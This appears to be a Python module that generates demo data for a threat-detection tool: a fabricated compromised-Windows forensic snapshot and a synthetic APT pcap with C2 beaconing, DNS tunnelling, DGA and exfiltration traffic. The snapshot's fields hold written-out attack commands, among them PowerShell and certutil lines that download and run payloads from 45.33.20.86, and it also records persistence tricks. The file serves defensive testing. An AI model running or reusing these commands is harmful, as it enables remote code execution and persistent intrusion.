# -*- coding: utf-8 -*-
"""演示数据: 合成APT流量pcap + 伪造Windows取证快照, 用于功能预览与自测"""
import random
import time


DEMO_IOCS = {
    "ips": ["45.33.20.86"],
    "domains": ["evil-update.com"],
    "process_names": ["update_svch0st.exe"],
    "file_hashes": [],
    "note": "演示IOC(部署真实环境前请在iocs.json中替换为自有威胁情报)",
}

DEMO_CONFIG_OVERRIDES = {
    "analysis": {"exfil_bytes": 300000},  # 演示pcap体量小, 降低外传阈值
}


def build_demo_system():
    """伪造一份 collect_all 结构的系统取证快照(Windows), 用于界面预览"""
    now = time.time()
    ts = lambda off=0: time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(now - off))
    return {
        "supported": True,
        "demo": True,
        "admin": True,
        "collected_at": now,
        "collected_at_h": ts(),
        "host": {"name": "PC-FIN-023", "system": "Windows", "release": "10",
                 "version": "10.0.19045", "arch": "AMD64",
                 "ips": ["192.168.1.66"], "admin": True},
        "note": "演示模式: 以下为模拟取证数据, 便于部署前预览界面与分析逻辑",
        "processes": [
            {"pid": 4, "name": "System", "path": "", "cmdline": "", "tag": ""},
            {"pid": 892, "name": "svchost.exe", "path": "C:\\Windows\\System32\\svchost.exe",
             "cmdline": "svchost.exe -k netsvcs", "tag": ""},
            {"pid": 2310, "name": "explorer.exe", "path": "C:\\Windows\\explorer.exe",
             "cmdline": "", "tag": ""},
            {"pid": 4821, "name": "update_svch0st.exe",
             "path": "C:\\Users\\fin\\AppData\\Local\\Temp\\update_svch0st.exe",
             "cmdline": "update_svch0st.exe --pipe c2.evil-update.com:443", "tag": "仿冒系统进程(svchost.exe)"},
            {"pid": 5102, "name": "powershell.exe",
             "path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
             "cmdline": "powershell.exe -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0...", "tag": ""},
            {"pid": 5340, "name": "msbuild.exe",
             "path": "C:\\Users\\Public\\Downloads\\msbuild.exe",
             "cmdline": "msbuild.exe project.xml", "tag": "可执行文件位于可疑目录"},
        ],
        "connections": [
            {"proto": "TCP", "laddr": "192.168.1.66", "lport": 49712,
             "raddr": "45.33.20.86", "rport": 443, "state": "ESTABLISHED",
             "pid": 4821, "name": "update_svch0st.exe"},
            {"proto": "TCP", "laddr": "192.168.1.66", "lport": 49780,
             "raddr": "192.168.1.20", "rport": 445, "state": "ESTABLISHED",
             "pid": 4, "name": "System"},
            {"proto": "TCP", "laddr": "192.168.1.66", "lport": 49890,
             "raddr": "94.130.116.90", "rport": 3333, "state": "ESTABLISHED",
             "pid": 5340, "name": "msbuild.exe"},
        ],
        "autostart": {
            "run_keys": [
                {"hive": "HKLM", "path": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
                 "name": "MicrosoftUpdateSvc",
                 "type": "REG_SZ",
                 "data": "\"C:\\Users\\fin\\AppData\\Local\\Temp\\update_svch0st.exe\" -s"},
                {"hive": "HKCU", "path": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                 "name": "OneDriveSync",
                 "type": "REG_SZ",
                 "data": "powershell.exe -w hidden -enc SQBFAFgAKAAoAG4AZQB3AC0A8gBqAGUAYwB0AA=="},
            ],
            "winlogon": {"Shell": "explorer.exe, C:\\Users\\Public\\winlgn.dll",
                         "Userinit": "userinit.exe,"},
            "autologon": {"DefaultUserName": "fin", "DefaultPassword": "P@ss2024"},
            "lsa": {"security_packages": ["kerberos", "msv1_0", "schannel", "wdigest", "mimilib"],
                    "notification_packages": ["scecli"]},
            "ifeo": [{"key": "taskmgr.exe", "data": "\"C:\\Users\\Public\\debug.exe\"",
                      "reg_path": r"HKLM\...\Image File Execution Options\taskmgr.exe"}],
            "service_dlls": [{"key": "WinHealthSvc", "data": "C:\\ProgramData\\WinHealth.dll",
                              "reg_path": r"HKLM\SYSTEM\CurrentControlSet\Services\WinHealthSvc\Parameters"}],
            "startup_folders": [{"path": "C:\\Users\\fin\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\svchost.vbs",
                                 "name": "svchost.vbs", "location": "当前用户启动文件夹"}],
            "scheduled_tasks": [
                {"name": "\\SystemHealthCheck", "status": "已就绪",
                 "author": "SYSTEM",
                 "action": "powershell.exe -w hidden -enc SQBFAFgAKABKAG8AYgA="},
                {"name": "\\Microsoft\\Windows\\Defrag\\ScheduledDefrag", "status": "已就绪",
                 "author": "Microsoft", "action": "defragsvc.exe"},
            ],
            "wmi_subscriptions": [
                {"consumer": "CommandLineEventConsumer:WinEvent",
                 "filter": "ProcessFilter: SELECT * FROM __InstanceCreationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_Process'",
                 "command": "powershell -nop -w hidden -c IEX((New-Object Net.WebClient).DownloadString('http://45.33.20.86/a.ps1'))",
                 "script": ""},
            ],
        },
        "events": {
            "admin": True, "errors": [],
            "logon_summary": [
                {"type": "5-服务", "count": 88, "last": ts(600), "ips": [], "users": ["NT AUTHORITY\\SYSTEM"]},
                {"type": "10-远程交互(RDP)", "count": 12, "last": ts(1800),
                 "ips": ["10.20.30.40"], "users": ["PC-FIN-023\\fin", "PC-FIN-023\\helpdesk"]},
                {"type": "2-交互式登录", "count": 9, "last": ts(300), "ips": [], "users": ["PC-FIN-023\\fin"]},
            ],
            "rdp_logons": [{"time": ts(1800), "user": "helpdesk", "src_ip": "10.20.30.40"},
                           {"time": ts(2600), "user": "helpdesk", "src_ip": "10.20.30.40"},
                           {"time": ts(1800), "user": "admin", "src_ip": "185.220.101.44"}],
            "failed_logons": [
                {"src_ip": "10.20.30.40", "user": "administrator", "count": 63, "last": ts(120)},
                {"src_ip": "10.20.30.40", "user": "fin", "count": 21, "last": ts(140)},
                {"src_ip": "10.20.30.41", "user": "administrator", "count": 12, "last": ts(400)},
                # 爆破成功后RDP登录案例: 爆破在1900秒前, RDP在1800秒前(10分钟后)
                {"src_ip": "185.220.101.44", "user": "admin", "count": 72, "last": ts(1900)},
            ],
            "service_installs": [
                {"time": ts(3600), "name": "WinRmSvcX",
                 "path": "C:\\Users\\Public\\WinRmSvcX.exe -svc", "account": "LocalSystem"},
                {"time": ts(9800), "name": "PSEXESVC", "path": "C:\\Windows\\PSEXESVC.exe", "account": "LocalSystem"},
            ],
            "new_users": [{"time": ts(4000), "user": "helpdesk$", "by": "administrator"}],
            "group_adds": [{"time": ts(3900), "group": "Administrators", "member": "helpdesk$", "by": "administrator"}],
            "audit_clears": [{"time": ts(4200)}],
            "proc_create": [{"time": ts(2400),
                             "cmdline": "certutil.exe -urlcache -f http://45.33.20.86/loader.exe C:\\Users\\Public\\loader.exe",
                             "process": "certutil.exe", "parent": "cmd.exe", "user": "fin"}],
            "powershell": [{"time": ts(2200),
                            "text": "IEX((New-Object Net.WebClient).DownloadString('http://45.33.20.86/ps/a.ps1'))",
                            "path": ""}],
            "sysmon": {"available": False},
        },
        "security": {
            "hosts": {"path": r"C:\Windows\System32\drivers\etc\hosts",
                      "entries": ["0.0.0.0 www.virustotal.com", "0.0.0.0 update.microsoft.com"],
                      "suspicious": ["0.0.0.0 www.virustotal.com", "0.0.0.0 update.microsoft.com"]},
            "firewall": [{"profile": "域配置文件", "state": "DISABLED"},
                         {"profile": "专用配置文件", "state": "ENABLED"},
                         {"profile": "公用配置文件", "state": "ENABLED"}],
            "prefetch": ["UPDATE_SVCH0ST.EXE-8B2C1F.pf", "PSEXESVC.EXE-9A1D0E.pf",
                         "POWERSHELL.EXE-3F2A5B.pf"],
            "users": ["Administrator", "DefaultAccount", "fin", "Guest", "helpdesk$"],
        },
    }


def build_demo_pcap(path, victim="192.168.1.66"):
    """合成一段 APT 行为流量: C2心跳/DNS隧道/DGA/横向扫描/外传 + 正常流量"""
    from scapy.all import (Ether, IP, TCP, UDP, DNS, DNSQR, DNSRR, Raw, PcapWriter)

    rng = random.Random(42)
    writer = PcapWriter(str(path), linktype=1, sync=True)
    t0 = time.time() - 2400

    def emit(t, pkt):
        pkt.time = t
        writer.write(pkt)

    def mac(seed):
        r = random.Random(seed)
        return "02:%02x:%02x:%02x:%02x:%02x" % (r.randint(0, 255), r.randint(0, 255),
                                                r.randint(0, 255), r.randint(0, 255), r.randint(0, 255))

    v_mac = mac(1); gw_mac = mac(2)

    def pair(t, src, sport, dst, dport, flags, payload=b"", seq=1000):
        pkt = (Ether(src=v_mac, dst=gw_mac) / IP(src=src, dst=dst, id=rng.randint(1, 65535)) /
               TCP(sport=sport, dport=dport, flags=flags, seq=seq, ack=2000))
        if payload:
            pkt = pkt / Raw(payload)
        emit(t, pkt)

    def dns_q(t, qname, qtype=1, txid=None, rcode=0, answers=None, txt=None):
        tid = txid or rng.randint(1, 65535)
        q = (Ether(src=v_mac, dst=gw_mac) / IP(src=victim, dst="8.8.8.8") /
             UDP(sport=rng.randint(40000, 60000), dport=53) /
             DNS(id=tid, rd=1, qd=DNSQR(qname=qname, qtype=qtype)))
        emit(t, q)
        if rcode or answers is not None:
            ans = None
            if answers:
                ans = DNSRR(rrname=qname, type=1, rdata=answers[0])
            elif txt:
                ans = DNSRR(rrname=qname, type=16, rdata=txt)
            r = (Ether(src=gw_mac, dst=v_mac) / IP(src="8.8.8.8", dst=victim) /
                 UDP(sport=53, dport=q[UDP].sport) /
                 DNS(id=tid, qr=1, rcode=rcode, qd=DNSQR(qname=qname, qtype=qtype), an=ans))
            emit(t + 0.02, r)

    # ---------------- 正常流量: DNS + HTTP ----------------
    t = t0
    for dom, ip in [("www.baidu.com", "110.242.68.4"), ("www.qq.com", "121.51.8.47"),
                    ("cdn.jsdelivr.net", "104.16.85.20"), ("mail.163.com", "123.126.97.79")]:
        dns_q(t, dom, answers=[ip]); t += 7
        pair(t, victim, rng.randint(49000, 60000), ip, 80, "S"); t += 0.01
        pair(t, ip, 80, victim, rng.randint(49000, 60000), "SA"); t += 0.01
        pair(t, victim, 50000, ip, 80, "PA", b"GET / HTTP/1.1\r\nHost: %s\r\n\r\n" % dom.encode()); t += 0.05
        pair(t, ip, 80, victim, 50000, "PA", b"HTTP/1.1 200 OK\r\nContent-Length: 300\r\n\r\n" + b"x" * 300); t += 0.3

    # ---------------- C2 心跳: 45.33.20.86:443 每60秒±2s, 持续24分钟 ----------------
    sport = 49712
    pair(t0 + 5, victim, sport, "45.33.20.86", 443, "S")
    pair(t0 + 5.01, "45.33.20.86", 443, victim, sport, "SA")
    for i in range(26):
        tt = t0 + 5 + i * 60 + rng.uniform(-2, 2)
        pair(tt, victim, sport, "45.33.20.86", 443, "PA", bytes(rng.getrandbits(8) for _ in range(rng.randint(80, 160))))
        pair(tt + 0.2, "45.33.20.86", 443, victim, sport, "PA", bytes(rng.getrandbits(8) for _ in range(rng.randint(200, 400))))

    # ---------------- DNS 隧道: TXT 长随机子域 -> evil-update.com ----------------
    for i in range(24):
        sub = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(36))
        dns_q(t0 + 20 + i * 45, "%s.t1.evil-update.com" % sub, qtype=16,
              txt="".join(rng.choice("ABCDEF0123456789") for _ in range(180)))
    # 编码A记录子域
    for i in range(16):
        sub = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(34))
        dns_q(t0 + 900 + i * 30, "%s.c2.evil-update.com" % sub, answers=["45.33.20.86"])

    # ---------------- DGA: 大量不存在域名 ----------------
    tlds = ["biz", "xyz", "top", "club"]
    for i in range(18):
        dom = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(14)) + "." + rng.choice(tlds)
        dns_q(t0 + 1000 + i * 12, dom, rcode=3)

    # ---------------- 横向: SMB 扫描内网 + RDP ----------------
    for i in range(1, 33):
        dst = "192.168.1.%d" % (100 + i)
        pair(t0 + 1500 + i * 0.6, victim, rng.randint(49000, 60000), dst, 445, "S")
    pair(t0 + 1560, victim, 49780, "192.168.1.20", 445, "PA", bytes(rng.getrandbits(8) for _ in range(400)))
    pair(t0 + 1565, victim, 49781, "192.168.1.20", 3389, "S")

    # ---------------- 数据外传: 大量POST到 103.44.10.5:8080 ----------------
    sport = 49880
    pair(t0 + 1800, victim, sport, "103.44.10.5", 8080, "S")
    pair(t0 + 1800.01, "103.44.10.5", 8080, victim, sport, "SA")
    for i in range(300):
        payload = b"POST /upload HTTP/1.1\r\nHost: 103.44.10.5:8080\r\n\r\n" + bytes(rng.getrandbits(8) for _ in range(1380))
        pair(t0 + 1801 + i * 0.05, victim, sport, "103.44.10.5", 8080, "PA", payload)

    writer.close()
    return str(path)


if __name__ == "__main__":
    import sys
    out = sys.argv[1] if len(sys.argv) > 1 else "demo_traffic.pcap"
    print(build_demo_pcap(out))
